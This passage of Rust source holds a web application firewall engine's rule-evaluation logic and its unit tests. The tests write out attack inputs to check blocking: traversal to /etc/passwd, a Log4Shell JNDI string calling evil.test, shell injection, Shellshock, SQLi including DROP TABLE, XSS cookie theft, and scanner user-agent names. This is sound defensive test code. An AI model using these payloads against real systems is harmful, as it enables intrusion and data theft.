                    lines.iter().map(|s| Cow::Borrowed(s.as_str())).collect();
                if self.eval_multi_with_negated(headers_matcher, &refs, &[], &mut decision) {
                    return decision;
                }
            }
        }

        decision
    }

    /// Phase 2 inspection: buffered request body (merged with Phase 1 `prior` decision).
    pub fn inspect_body(
        &self,
        path: &str,
        client_ip: Option<IpAddr>,
        body: &[u8],
        mut prior: WafDecision,
    ) -> WafDecision {
        if prior.passed || !self.is_enabled() || !self.inspect_body {
            return prior;
        }
        let body_matcher = self.static_matcher(&WafTarget::Body);
        if (prior.blocked && !body_matcher.has_pass)
            || self.is_excluded(path, client_ip)
            || body_matcher.is_empty()
        {
            return prior;
        }
        if body.is_empty() {
            if !body_matcher.negated_rules.is_empty() {
                let _ = self.eval_negated_only(body_matcher, "", &mut prior);
            }
            return prior;
        }
        let raw = String::from_utf8_lossy(body);
        let plus_as_space = prior.body_is_form_urlencoded;
        if (raw.contains('%') || (plus_as_space && raw.contains('+')))
            && self.eval_positive_only(body_matcher, &raw, &mut prior)
        {
            return prior;
        }
        let decoded = normalize_percent_decoded(&raw, plus_as_space);
        let _ = self.eval_matcher(body_matcher, &decoded, &mut prior);
        prior
    }

    fn eval_header_values(
        &self,
        matcher: &TargetMatcher,
        values: header::GetAll<'_, header::HeaderValue>,
        percent_decode: bool,
        decision: &mut WafDecision,
    ) -> bool {
        if matcher.negated_rules.is_empty() {
            for val in values {
                let raw = String::from_utf8_lossy(val.as_bytes());
                if percent_decode {
                    if raw.contains('%') && self.eval_positive_only(matcher, &raw, decision) {
                        return true;
                    }
                    let decoded = normalize_percent_decoded(&raw, false);
                    if self.eval_positive_only(matcher, &decoded, decision) {
                        return true;
                    }
                } else if self.eval_positive_only(matcher, &raw, decision) {
                    return true;
                }
            }
            return false;
        }

        let raw_owned: Vec<Cow<'_, str>> = values
            .iter()
            .map(|val| String::from_utf8_lossy(val.as_bytes()))
            .collect();
        if percent_decode {
            let mut raw_pct = Vec::new();
            let mut decoded_vals = Vec::with_capacity(raw_owned.len());
            for raw in &raw_owned {
                if raw.contains('%') {
                    raw_pct.push(raw.as_ref());
                }
                decoded_vals.push(normalize_percent_decoded(raw, false));
            }
            self.eval_multi_with_negated(matcher, &decoded_vals, &raw_pct, decision)
        } else {
            self.eval_multi_with_negated(matcher, &raw_owned, &[], decision)
        }
    }

    /// Evaluates multi-value header/cookie targets containing negated rules so that:
    /// 1) positive `Pass` rules short-circuit first,
    /// 2) negated `Pass` rules fire ONLY when NO value matches their regex,
    /// 3) positive `Log`/`Deny` rules run across raw + decoded values,
    /// 4) negated `Log`/`Deny` rules run across decoded values (or `""` if absent).
    fn eval_multi_with_negated(
        &self,
        matcher: &TargetMatcher,
        decoded_values: &[Cow<'_, str>],
        raw_values: &[&str],
        decision: &mut WafDecision,
    ) -> bool {
        // 1. Evaluate `Pass` rules (positive first, then negated requiring ALL values not to match).
        if matcher.has_pass {
            if let Some(set) = &matcher.positive_set {
                for raw in raw_values {
                    for pat_idx in set.matches(raw).into_iter() {
                        let rule_idx = matcher.positive_rule_indices[pat_idx];
                        if self.rules[rule_idx].action == WafAction::Pass {
                            return self.record_match(rule_idx, decision);
                        }
                    }
                }
                for val in decoded_values {
                    for pat_idx in set.matches(val).into_iter() {
                        let rule_idx = matcher.positive_rule_indices[pat_idx];
                        if self.rules[rule_idx].action == WafAction::Pass {
                            return self.record_match(rule_idx, decision);
                        }
                    }
                }
            }
            for (re, rule_idx) in &matcher.negated_rules {
                if self.rules[*rule_idx].action == WafAction::Pass {
                    let any_match = if decoded_values.is_empty() {
                        re.is_match("")
                    } else {
                        decoded_values.iter().any(|v| re.is_match(v))
                    };
                    if !any_match {
                        return self.record_match(*rule_idx, decision);
                    }
                }
            }
        }

        if decision.blocked {
            return false;
        }

        // 2. Evaluate non-Pass positive rules across raw + decoded values.
        if let Some(set) = &matcher.positive_set {
            for raw in raw_values {
                for pat_idx in set.matches(raw).into_iter() {
                    let rule_idx = matcher.positive_rule_indices[pat_idx];
                    if self.rules[rule_idx].action == WafAction::Pass {
                        continue;
                    }
                    if self.record_match(rule_idx, decision) {
                        return true;
                    }
                    if decision.blocked {
                        return false;
                    }
                }
            }
            for val in decoded_values {
                for pat_idx in set.matches(val).into_iter() {
                    let rule_idx = matcher.positive_rule_indices[pat_idx];
                    if self.rules[rule_idx].action == WafAction::Pass {
                        continue;
                    }
                    if self.record_match(rule_idx, decision) {
                        return true;
                    }
                    if decision.blocked {
                        return false;
                    }
                }
            }
        }

        // 3. Evaluate non-Pass negated rules across decoded values (or `""` if absent).
        for (re, rule_idx) in &matcher.negated_rules {
            if self.rules[*rule_idx].action == WafAction::Pass {
                continue;
            }
            let triggered = if decoded_values.is_empty() {
                !re.is_match("")
            } else {
                decoded_values.iter().any(|v| !re.is_match(v))
            };
            if triggered {
                if self.record_match(*rule_idx, decision) {
                    return true;
                }
                if decision.blocked {
                    return false;
                }
            }
        }
        false
    }

    fn eval_raw_only(
        &self,
        matcher: &TargetMatcher,
        raw_value: &str,
        decision: &mut WafDecision,
    ) -> bool {
        let Some(set) = &matcher.raw_only_set else {
            return false;
        };
        if decision.blocked {
            return false;
        }
        for pat_idx in set.matches(raw_value).into_iter() {
            let rule_idx = matcher.raw_only_rule_indices[pat_idx];
            if self.record_match(rule_idx, decision) {
                return true;
            }
            if decision.blocked {
                return false;
            }
        }
        false
    }

    /// Evaluates only `positive_set` in `matcher` against `value` (used on raw percent-encoded
    /// inputs so negated `Pass`/`Deny` rules never misfire before decoding).
    fn eval_positive_only(
        &self,
        matcher: &TargetMatcher,
        value: &str,
        decision: &mut WafDecision,
    ) -> bool {
        let Some(set) = &matcher.positive_set else {
            return false;
        };
        if decision.blocked {
            if !matcher.has_pass {
                return false;
            }
            for pat_idx in set.matches(value).into_iter() {
                let rule_idx = matcher.positive_rule_indices[pat_idx];
                if self.rules[rule_idx].action == WafAction::Pass {
                    return self.record_match(rule_idx, decision);
                }
            }
            return false;
        }

        let matches = set.matches(value);
        if matcher.has_pass {
            for pat_idx in matches.iter() {
                let rule_idx = matcher.positive_rule_indices[pat_idx];
                if self.rules[rule_idx].action == WafAction::Pass {
                    return self.record_match(rule_idx, decision);
                }
            }
        }
        for pat_idx in matches.into_iter() {
            let rule_idx = matcher.positive_rule_indices[pat_idx];
            if self.rules[rule_idx].action == WafAction::Pass {
                continue;
            }
            if self.record_match(rule_idx, decision) {
                return true;
            }
            if decision.blocked {
                return false;
            }
        }
        false
    }

    /// Evaluates all rules in `matcher` against `value` (decoded/normalized form).
    /// Returns `true` if inspection should short-circuit (explicit `Pass`, or already `blocked`
    /// when no `Pass` rules exist in the engine).
    fn eval_matcher(
        &self,
        matcher: &TargetMatcher,
        value: &str,
        decision: &mut WafDecision,
    ) -> bool {
        if matcher.positive_set.is_none() && matcher.negated_rules.is_empty() {
            return false;
        }
        // When already blocked (only reachable if `self.has_pass_rules` is true), only check
        // `Pass` rules that could allowlist the request.
        if decision.blocked {
            if !matcher.has_pass {
                return false;
            }
            if let Some(set) = &matcher.positive_set {
                for pat_idx in set.matches(value).into_iter() {
                    let rule_idx = matcher.positive_rule_indices[pat_idx];
                    if self.rules[rule_idx].action == WafAction::Pass {
                        return self.record_match(rule_idx, decision);
                    }
                }
            }
            for (re, rule_idx) in &matcher.negated_rules {
                if self.rules[*rule_idx].action == WafAction::Pass && !re.is_match(value) {
                    return self.record_match(*rule_idx, decision);
                }
            }
            return false;
        }

        let pos_matches = matcher.positive_set.as_ref().map(|set| set.matches(value));

        // Evaluate `Pass` rules ahead of `Deny`/`Log` rules so allowlist rules genuinely override
        // built-in OWASP `Deny` rules on the same target.
        if matcher.has_pass {
            if let Some(ref matches) = pos_matches {
                for pat_idx in matches.iter() {
                    let rule_idx = matcher.positive_rule_indices[pat_idx];
                    if self.rules[rule_idx].action == WafAction::Pass {
                        return self.record_match(rule_idx, decision);
                    }
                }
            }
            for (re, rule_idx) in &matcher.negated_rules {
                if self.rules[*rule_idx].action == WafAction::Pass && !re.is_match(value) {
                    return self.record_match(*rule_idx, decision);
                }
            }
        }

        if let Some(matches) = pos_matches {
            for pat_idx in matches.into_iter() {
                let rule_idx = matcher.positive_rule_indices[pat_idx];
                if self.rules[rule_idx].action == WafAction::Pass {
                    continue;
                }
                if self.record_match(rule_idx, decision) {
                    return true;
                }
                if decision.blocked {
                    return false;
                }
            }
        }
        for (re, rule_idx) in &matcher.negated_rules {
            if self.rules[*rule_idx].action == WafAction::Pass {
                continue;
            }
            if !re.is_match(value) {
                if self.record_match(*rule_idx, decision) {
                    return true;
                }
                if decision.blocked {
                    return false;
                }
            }
        }
        false
    }

    /// Evaluates only negated rules in `matcher` against `value` (used when an optional header,
    /// query, cookie, or body is absent so negated rules like `!@streq` cannot be bypassed).
    fn eval_negated_only(
        &self,
        matcher: &TargetMatcher,
        value: &str,
        decision: &mut WafDecision,
    ) -> bool {
        if matcher.negated_rules.is_empty() {
            return false;
        }
        if matcher.has_pass {
            for (re, rule_idx) in &matcher.negated_rules {
                if self.rules[*rule_idx].action == WafAction::Pass && !re.is_match(value) {
                    return self.record_match(*rule_idx, decision);
                }
            }
        }
        if decision.blocked {
            return false;
        }
        for (re, rule_idx) in &matcher.negated_rules {
            if self.rules[*rule_idx].action == WafAction::Pass {
                continue;
            }
            if !re.is_match(value) {
                if self.record_match(*rule_idx, decision) {
                    return true;
                }
                if decision.blocked {
                    return false;
                }
            }
        }
        false
    }

    fn record_match(&self, rule_idx: usize, decision: &mut WafDecision) -> bool {
        let rule = &self.rules[rule_idx];
        match rule.action {
            WafAction::Pass => {
                let form_flag = decision.body_is_form_urlencoded;
                *decision = WafDecision {
                    blocked: false,
                    detected: false,
                    passed: true,
                    status: self.status,
                    total_score: 0,
                    matched_rules: Vec::new(),
                    body_is_form_urlencoded: form_flag,
                };
                return true;
            }
            WafAction::Continue => {}
            WafAction::Log => {
                if !decision.matched_rules.iter().any(|m| m.id == rule.id) {
                    decision.detected = true;
                    decision.matched_rules.push(WafMatch {
                        id: rule.id,
                        category: rule.category.clone(),
                        score: 0,
                        msg: rule.msg.clone(),
                    });
                }
            }
            WafAction::Deny => {
                if !decision.matched_rules.iter().any(|m| m.id == rule.id) {
                    decision.detected = true;
                    decision.total_score = decision.total_score.saturating_add(rule.score);
                    decision.matched_rules.push(WafMatch {
                        id: rule.id,
                        category: rule.category.clone(),
                        score: rule.score,
                        msg: rule.msg.clone(),
                    });
                    if self.mode == WafMode::On && decision.total_score >= self.anomaly_threshold {
                        if !decision.blocked {
                            decision.blocked = true;
                            decision.status = rule.status.unwrap_or(self.status);
                        }
                        return !self.has_pass_rules;
                    }
                }
            }
        }
        false
    }
}

fn headers_are_form_urlencoded(headers: &HeaderMap) -> bool {
    headers.get_all(header::CONTENT_TYPE).iter().any(|ct_val| {
        let Ok(ct_str) = ct_val.to_str() else {
            return false;
        };
        ct_str.split(',').any(|part| {
            part.split(';')
                .next()
                .unwrap_or("")
                .trim()
                .eq_ignore_ascii_case("application/x-www-form-urlencoded")
        })
    })
}

fn is_inspectable_content_type(mime: &str) -> bool {
    !(mime.is_empty()
        || mime == "application/grpc"
        || mime.starts_with("application/grpc+")
        || mime == "application/octet-stream"
        || mime == "application/wasm"
        || mime.starts_with("image/")
        || mime.starts_with("video/")
        || mime.starts_with("audio/")
        || mime.starts_with("font/"))
}

/// Applies up to 4 passes of percent-decoding (plus `+` -> space when `plus_as_space` is true)
/// without ever panicking on invalid UTF-8 or malformed percent escapes.
fn normalize_percent_decoded(input: &str, plus_as_space: bool) -> Cow<'_, str> {
    let needs_plus = plus_as_space && input.contains('+');
    let needs_pct = input.contains('%');
    if !needs_plus && !needs_pct {
        return Cow::Borrowed(input);
    }
    let mut current = if needs_plus {
        input.replace('+', " ")
    } else {
        input.to_owned()
    };
    for _ in 0..4 {
        if !current.contains('%') {
            break;
        }
        let decoded = percent_encoding::percent_decode_str(&current)
            .decode_utf8_lossy()
            .into_owned();
        if decoded == current {
            break;
        }
        current = decoded;
    }
    Cow::Owned(current)
}

#[cfg(test)]
mod tests {
    use std::time::Instant;

    use http::HeaderValue;

    use super::*;

    fn owasp_engine() -> WafEngine {
        WafEngine::compile(&WafConfig {
            preset_owasp: true,
            inspect_body: true,
            ..WafConfig::default()
        })
        .unwrap()
    }

    #[test]
    fn owasp_preset_blocks_all_six_attack_categories() {
        let engine = owasp_engine();
        let ip: IpAddr = "203.0.113.10".parse().unwrap();

        // 1. Protocol: NUL byte & double-encoded traversal
        let d =
            engine.inspect_request("GET", "/file.txt%00.png", None, &HeaderMap::new(), Some(ip));
        assert!(d.blocked, "NUL byte must block: {d:?}");
        assert!(d.matched_rules.iter().any(|m| m.category == "protocol"));

        let d = engine.inspect_request(
            "GET",
            "/%252e%252e%252fetc/passwd",
            None,
            &HeaderMap::new(),
            Some(ip),
        );
        assert!(d.blocked, "double-encoded traversal must block: {d:?}");

        // 2. LFI
        for (path, q) in [
            ("/../../etc/passwd", None),
            ("/download", Some("file=..%2f..%2fetc%2fpasswd")),
            ("/.env", None),
            ("/.git/config", None),
            (
                "/index.php",
                Some("p=php://filter/convert.base64-encode/resource=index"),
            ),
            ("/proc/self/environ", None),
        ] {
            let d = engine.inspect_request("GET", path, q, &HeaderMap::new(), Some(ip));
            assert!(d.blocked, "LFI must block ({path:?}, {q:?}): {d:?}");
            assert!(d.matched_rules.iter().any(|m| m.category == "lfi"));
        }

        // 3. RCE (Log4Shell, shell injection, SSTI, Shellshock)
        let mut log4j_hdrs = HeaderMap::new();
        log4j_hdrs.insert(
            header::USER_AGENT,
            HeaderValue::from_static("${jndi:ldap://evil.test/a}"),
        );
        let d = engine.inspect_request("GET", "/", None, &log4j_hdrs, Some(ip));
        assert!(d.blocked && d.matched_rules.iter().any(|m| m.category == "rce"));

        let d = engine.inspect_request(
            "GET",
            "/ping",
            Some("host=1.1.1.1;cat+/etc/hosts"),
            &HeaderMap::new(),
            Some(ip),
        );
        assert!(d.blocked, "shell injection must block: {d:?}");

        let d = engine.inspect_request(
            "GET",
            "/render",
            Some("tpl={{7*7}}"),
            &HeaderMap::new(),
            Some(ip),
        );
        assert!(d.blocked && d.matched_rules.iter().any(|m| m.category == "rce"));

        let mut ss_hdrs = HeaderMap::new();
        ss_hdrs.insert(
            header::USER_AGENT,
            HeaderValue::from_static("() { :; }; /bin/echo vulnerable"),
        );
        let d = engine.inspect_request("GET", "/", None, &ss_hdrs, Some(ip));
        assert!(d.blocked && d.matched_rules.iter().any(|m| m.category == "rce"));

        // 4. SQLi (URI/Query + Body)
        for q in [
            "id=1+UNION+SELECT+username,password+FROM+users",
            "user=admin'+OR+'1'='1",
            "id=1;WAITFOR+DELAY+'0:0:5'",
            "id=1+AND+SLEEP(5)",
            "q=1;DROP+TABLE+users",
            "t=INFORMATION_SCHEMA.TABLES",
        ] {
            let d = engine.inspect_request("GET", "/search", Some(q), &HeaderMap::new(), Some(ip));
            assert!(d.blocked, "SQLi must block ({q}): {d:?}");
            assert!(d.matched_rules.iter().any(|m| m.category == "sqli"));
        }
        let p1 = engine.inspect_request("POST", "/api/login", None, &HeaderMap::new(), Some(ip));
        assert!(!p1.blocked);
        let p2 = engine.inspect_body(
            "/api/login",
            Some(ip),
            br#"{"user":"admin' UNION ALL SELECT 1,2,3--","pass":"x"}"#,
            p1,
        );
        assert!(p2.blocked && p2.matched_rules.iter().any(|m| m.category == "sqli"));

        // 5. XSS
        for q in [
            "q=<script>alert(1)</script>",
            "url=javascript:alert(document.cookie)",
            "img=<img+src=x+onerror=alert(1)>",
            "svg=<svg/onload=alert(1)>",
            "f=<iframe+src=evil>",
        ] {
            let d = engine.inspect_request("GET", "/comment", Some(q), &HeaderMap::new(), Some(ip));
            assert!(d.blocked, "XSS must block ({q}): {d:?}");
            assert!(d.matched_rules.iter().any(|m| m.category == "xss"));
        }

        // 6. Scanners
        for ua in [
            "sqlmap/1.7",
            "Nikto/2.1.6",
            "Nuclei - Open-source project",
            "gobuster/3.6",
        ] {
            let mut h = HeaderMap::new();
            h.insert(header::USER_AGENT, HeaderValue::from_str(ua).unwrap());
            let d = engine.inspect_request("GET", "/", None, &h, Some(ip));
            assert!(d.blocked, "Scanner UA must block ({ua}): {d:?}");
            assert!(d.matched_rules.iter().any(|m| m.category == "scanner"));
        }
    }

    #[test]
    fn owasp_preset_zero_false_positives_on_normal_traffic() {
        let engine = owasp_engine();
        let ip: IpAddr = "198.51.100.25".parse().unwrap();
        let mut h = HeaderMap::new();
        h.insert(
            header::USER_AGENT,
            HeaderValue::from_static(
                "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36",
            ),
        );
        h.insert(
            header::COOKIE,
            HeaderValue::from_static("session=eyJhbGciOiJIUzI1NiJ9.abc.def; theme=dark"),
        );
        h.insert(
            header::CONTENT_TYPE,
            HeaderValue::from_static("application/json"),
        );

        for (method, path, q) in [
            ("GET", "/", None),
            (
                "GET",
                "/api/v1/users/42",
                Some("page=2&limit=50&sort=created_at"),
            ),
            ("GET", "/assets/script.js", None),
            (
                "GET",
                "/blog/union-station-selection",
                Some("q=select+your+option&order=asc"),
            ),
            ("GET", "/docs/environment-variables", None),
            ("POST", "/api/v1/orders", Some("currency=USD")),
            // Regression: RCE 932_110 must NOT false-positive on query parameter separators (&id=, &cat=, &sh=, &nc=, &php=).
            (
                "GET",
                "/items",
                Some("page=1&id=42&cat=books&sh=1&nc=0&php=8&perl=5&ruby=3"),
            ),
            // Regression: XSS 941_120 must NOT false-positive on normal query parameter names (?onchange=, ?onload=).
            (
                "GET",
                "/settings",
                Some("onchange=1&onload=true&onerror=retry&onsubmit=save"),
            ),
        ] {
            let d = engine.inspect_request(method, path, q, &h, Some(ip));
            assert!(
                !d.blocked && !d.detected,
                "False positive on {method} {path} {q:?}: {d:?}"
            );
        }

        // Regression: form bodies with &id=, &cat=, &sh= and cookies with onfocus= must be allowed.
        let mut form_hdrs = h.clone();
        form_hdrs.insert(
            header::CONTENT_TYPE,
            HeaderValue::from_static("application/x-www-form-urlencoded"),
        );
        form_hdrs.insert(
            header::COOKIE,
            HeaderValue::from_static("onfocus=1; onchange=2; session=abc"),
        );
        let p1 = engine.inspect_request("POST", "/form", None, &form_hdrs, Some(ip));
        assert!(!p1.blocked && !p1.detected, "cookie false positive: {p1:?}");
        let p2 = engine.inspect_body(
            "/form",
            Some(ip),
            b"name=alice&id=123&cat=books&sh=1&onchange=1&onload=true",
            p1,
        );
        assert!(
            !p2.blocked && !p2.detected,
            "False positive on clean form body: {p2:?}"
        );

        let p1 = engine.inspect_request("POST", "/api/v1/orders", None, &h, Some(ip));
        let clean_body = br#"{"customer":"Alice O'Connor","note":"Dog & cat story; select option 1 or 2 -- thanks!","items":[{"sku":"book-1","qty":2}]}"#;
        let p2 = engine.inspect_body("/api/v1/orders", Some(ip), clean_body, p1);
        assert!(
            !p2.blocked && !p2.detected,
            "False positive on clean JSON body: {p2:?}"
        );
    }

    #[test]
    fn modes_exclusions_and_should_inspect_body_guards() {
        let mut cfg = WafConfig {
            mode: WafMode::DetectionOnly,
            preset_owasp: true,
            inspect_body: true,
            exclude_paths: vec!["/xhttp/*".to_owned(), "/health".to_owned()],
            exclude_ips: vec!["10.0.0.0/8".to_owned()],
            exclude_categories: vec!["scanner".to_owned()],
            exclude_rules: vec![941_100],
            ..WafConfig::default()
        };
        let engine = WafEngine::compile(&cfg).unwrap();

        // DetectionOnly detects without blocking
        let d = engine.inspect_request(
            "GET",
            "/search",
            Some("id=1+UNION+SELECT+1"),
            &HeaderMap::new(),
            Some("203.0.113.5".parse().unwrap()),
        );
        assert!(!d.blocked && d.detected);

        // Excluded path bypasses WAF
        let d = engine.inspect_request(
            "GET",
            "/xhttp/stream",
            Some("id=1+UNION+SELECT+1"),
            &HeaderMap::new(),
            Some("203.0.113.5".parse().unwrap()),
        );
        assert!(!d.blocked && !d.detected);

        // Excluded IP bypasses WAF
        let d = engine.inspect_request(
            "GET",
            "/search",
            Some("id=1+UNION+SELECT+1"),
            &HeaderMap::new(),
            Some("10.1.2.3".parse().unwrap()),
        );
        assert!(!d.blocked && !d.detected);

        // Excluded category (scanner) & excluded rule (941100)
        let mut ua = HeaderMap::new();
        ua.insert(header::USER_AGENT, HeaderValue::from_static("sqlmap/1.8"));
        let d = engine.inspect_request("GET", "/", None, &ua, None);
        assert!(!d.detected);
        let d = engine.inspect_request(
            "GET",
            "/",
            Some("x=<script>1</script>"),
            &HeaderMap::new(),
            None,
        );
        assert!(!d.detected);

        // should_inspect_body: skip WebSocket, gRPC, octet-stream, GET, excluded path/IP
        cfg.mode = WafMode::On;
        let engine = WafEngine::compile(&cfg).unwrap();
        let json_hdrs = {
            let mut m = HeaderMap::new();
            m.insert(
                header::CONTENT_TYPE,
                HeaderValue::from_static("application/json; charset=utf-8"),
            );
            m
        };
        assert!(engine.should_inspect_body(&Method::POST, &json_hdrs, "/api/data", None));
        assert!(!engine.should_inspect_body(&Method::GET, &json_hdrs, "/api/data", None));
        assert!(!engine.should_inspect_body(&Method::POST, &json_hdrs, "/xhttp/up", None));
        assert!(!engine.should_inspect_body(
            &Method::POST,
            &json_hdrs,
            "/api/data",
            Some("10.0.0.1".parse().unwrap()),
        ));

        // Arbitrary `Upgrade` header on POST/PUT/PATCH must NOT bypass Phase 2 body inspection;
        // genuine WebSocket upgrades use GET (already skipped above).
        let mut ws_hdrs = json_hdrs.clone();
        ws_hdrs.insert(header::UPGRADE, HeaderValue::from_static("websocket"));
        assert!(engine.should_inspect_body(&Method::POST, &ws_hdrs, "/ws", None));
        assert!(!engine.should_inspect_body(&Method::GET, &ws_hdrs, "/ws", None));

        for ct in [
            "application/grpc",
            "application/grpc+proto",
            "application/octet-stream",
            "application/wasm",
            "image/png",
            "video/mp4",
            "audio/mpeg",
            "font/woff2",
        ] {
            let mut m = HeaderMap::new();
            m.insert(header::CONTENT_TYPE, HeaderValue::from_static(ct));
            assert!(
                !engine.should_inspect_body(&Method::POST, &m, "/upload", None),
                "{ct}"
            );
        }
        for ct in [
            "application/x-www-form-urlencoded",
            "application/xml",
            "application/problem+json",
            "multipart/form-data; boundary=abc",
            "text/plain",
            "text/event-stream",
            "application/javascript",
            "application/x-ndjson",
            "multipart/mixed",
            "x/y",
            "application/octet-stream, application/json; charset=utf-8",
        ] {
            let mut m = HeaderMap::new();
            m.insert(header::CONTENT_TYPE, HeaderValue::from_static(ct));
            assert!(
                engine.should_inspect_body(&Method::POST, &m, "/submit", None),
                "{ct}"
            );
        }
        // Missing or empty Content-Type on POST/PUT/PATCH with body inspects; explicit Content-Length: 0 skips.
        assert!(engine.should_inspect_body(&Method::POST, &HeaderMap::new(), "/submit", None));
        let mut empty_ct = HeaderMap::new();
        empty_ct.insert(header::CONTENT_TYPE, HeaderValue::from_static("   "));
        assert!(
            engine.should_inspect_body(&Method::POST, &empty_ct, "/submit", None),
            "empty Content-Type header must fall through to missing-Content-Type inspection"
        );
        let mut zero_len = HeaderMap::new();
        zero_len.insert(header::CONTENT_LENGTH, HeaderValue::from_static("0"));
        assert!(!engine.should_inspect_body(&Method::POST, &zero_len, "/submit", None));
    }

    #[test]
    fn seclang_parser_handles_directives_continuations_includes_and_rejects_unknown() {
        let dir = std::env::temp_dir().join(format!("raddy-waf-sec-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(
            dir.join("extra.conf"),
            r#"
# Included custom rule with continuation
SecRule REQUEST_HEADERS:User-Agent "@pm badbot evilcrawler" \
    "id:2001,phase:1,deny,status:406,msg:'Blocked bad bot'"
"#,
        )
        .unwrap();

        let mut cfg = WafConfig::default();
        parse_seclang_directives(
            r#"
# Top-level SecLang config
SecRuleEngine On
SecRequestBodyAccess On
SecRequestBodyLimit 65536
SecRequestBodyLimitAction Reject
SecRuleRemoveById 942140 941100-941102
Include extra.conf
SecRule REQUEST_URI|ARGS "@rx (?i)admin-secret" \
    "id:2002,phase:1,deny,status:403,t:lowercase,t:urlDecodeUni,msg:'Secret path blocked'"
SecRule REQUEST_METHOD "!@streq GET" "id:2003,phase:1,log,msg:'Non-GET method'"
"#,
            Some(&dir),
            &mut cfg,
        )
        .unwrap();

        assert_eq!(cfg.mode, WafMode::On);
        assert!(cfg.inspect_body);
        assert_eq!(cfg.max_body_bytes, 65536);
        assert_eq!(cfg.body_limit_action, WafBodyLimitAction::Reject);
        assert!(cfg.exclude_rules.contains(&942_140));
        assert!(cfg.exclude_rules.contains(&941_101));
        assert_eq!(cfg.rules.len(), 3);
        assert_eq!(cfg.included_files.0.len(), 1);
        assert_eq!(cfg.referenced_files().len(), 1);

        let engine = WafEngine::compile(&cfg).unwrap();
        let mut h = HeaderMap::new();
        h.insert(
            header::USER_AGENT,
            HeaderValue::from_static("MyEvilCrawler/1.0"),
        );
        let d = engine.inspect_request("GET", "/", None, &h, None);
        assert!(d.blocked && d.status == 406 && d.matched_rules[0].id == 2001);

        let d = engine.inspect_request("POST", "/ok", None, &HeaderMap::new(), None);
        assert!(!d.blocked && d.detected && d.matched_rules[0].id == 2003);

        // Unknown SecLang directive MUST error (no silent ignore)
        let mut bad_cfg = WafConfig::default();
        assert!(
            parse_seclang_directives("SecRuleEngin On", None, &mut bad_cfg).is_err(),
            "typo directive must fail"
        );
        assert!(
            parse_seclang_directives(
                "SecRule ARGS \"@bogus foo\" \"id:1,deny\"",
                None,
                &mut bad_cfg
            )
            .is_err()
        );

        std::fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn redos_proof_and_adversarial_malformed_inputs_never_panic() {
        let engine = owasp_engine();
        // Classic ReDoS stress payload (64 KiB repetitive input) must finish in milliseconds.
        let evil = format!("a={}&b={}", "a".repeat(32 * 1024), "<".repeat(32 * 1024));
        let start = Instant::now();
        let _ = engine.inspect_request("GET", "/test", Some(&evil), &HeaderMap::new(), None);
        assert!(
            start.elapsed().as_millis() < 500,
            "WAF must run in linear time without catastrophic backtracking"
        );

        // Invalid UTF-8 & weird percent-encodings in headers/body must never panic.
        let mut weird_hdrs = HeaderMap::new();
        weird_hdrs.insert(
            header::COOKIE,
            HeaderValue::from_bytes(b"a=%ZZ%2%ff\x80\xfe; b=1").unwrap(),
        );
        let p1 = engine.inspect_request(
            "POST",
            "/%ZZ/%2/%c0%af",
            Some("x=%ff%fe"),
            &weird_hdrs,
            None,
        );
        let _ = engine.inspect_body("/%ZZ", None, b"\xff\xfe\x00%25%2%ZZ", p1);
    }

    #[test]
    fn seclang_include_ordering_cycle_depth_and_json_round_trip() {
        let dir = std::env::temp_dir().join(format!("raddy-waf-inc-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();

        // Ordering: included file sets SecRuleEngine On, caller overrides to DetectionOnly afterward.
        std::fs::write(
            dir.join("base.conf"),
            "SecRuleEngine On\nSecRule ARGS \"@contains trigger\" \"id:3001,deny\"\n",
        )
        .unwrap();
        let mut cfg = WafConfig::default();
        parse_seclang_directives(
            "Include base.conf\nSecRuleEngine DetectionOnly\n",
            Some(&dir),
            &mut cfg,
        )
        .unwrap();
        let engine = WafEngine::compile(&cfg).unwrap();
        assert_eq!(engine.mode(), WafMode::DetectionOnly);
        assert_eq!(
            engine.rules.len(),
            1,
            "included rule must not be duplicated"
        );
        let d = engine.inspect_request("GET", "/", Some("x=trigger"), &HeaderMap::new(), None);
        assert!(!d.blocked && d.detected);

        // JSON round-trip preserves equality, overrides, rule count, and referenced_files().
        let json = serde_json::to_string(&cfg).unwrap();
        let decoded: WafConfig = serde_json::from_str(&json).unwrap();
        assert_eq!(decoded, cfg);
        decoded.validate(Some(&dir)).unwrap();
        let roundtrip_engine = WafEngine::compile_with_base(&decoded, Some(&dir)).unwrap();
        assert_eq!(roundtrip_engine.mode(), WafMode::DetectionOnly);
        assert_eq!(
            roundtrip_engine.rules.len(),
            1,
            "JSON round-trip must not re-load included file or duplicate rules"
        );
        let d = roundtrip_engine.inspect_request(
            "GET",
            "/",
            Some("x=trigger"),
            &HeaderMap::new(),
            None,
        );
        assert!(!d.blocked && d.detected);
        // User-authored JSON must NOT be able to spoof internal `included_files` or `seclang_overrides`.
        assert!(serde_json::from_str::<WafConfig>(r#"{"included_files":["base.conf"]}"#).is_err());
        assert!(
            serde_json::from_str::<WafConfig>(r#"{"seclang_overrides":{"mode":true}}"#).is_err()
        );

        // Explicit JSON `"mode": "on"` must NOT be downgraded by vendor rules_file containing DetectionOnly.
        std::fs::write(
            dir.join("vendor_detect.conf"),
            "SecRuleEngine DetectionOnly\nSecRule ARGS \"@contains vblock\" \"id:3099,deny\"\n",
        )
        .unwrap();
        let json_explicit_on = serde_json::json!({
            "mode": "on",
            "rules_files": [dir.join("vendor_detect.conf")],
        })
        .to_string();
        let explicit_on_cfg: WafConfig = serde_json::from_str(&json_explicit_on).unwrap();
        let explicit_on_engine = WafEngine::compile(&explicit_on_cfg).unwrap();
        assert_eq!(explicit_on_engine.mode(), WafMode::On);
        let d_block = explicit_on_engine.inspect_request(
            "GET",
            "/",
            Some("x=vblock"),
            &HeaderMap::new(),
            None,
        );
        assert!(
            d_block.blocked,
            "explicit JSON mode:on must not be downgraded"
        );

        // Explicit Caddyfile marker `mark_explicit_mode()` also prevents downgrade.
        let mut marked_cfg = WafConfig {
            mode: WafMode::On,
            rules_files: vec![dir.join("vendor_detect.conf")],
            ..WafConfig::default()
        };
        marked_cfg.mark_explicit_mode();
        assert_eq!(WafEngine::compile(&marked_cfg).unwrap().mode(), WafMode::On);

        // External rules_files must NOT overwrite explicit caller overrides and must dedup by ID.
        let mut override_cfg = WafConfig {
            mode: WafMode::DetectionOnly,
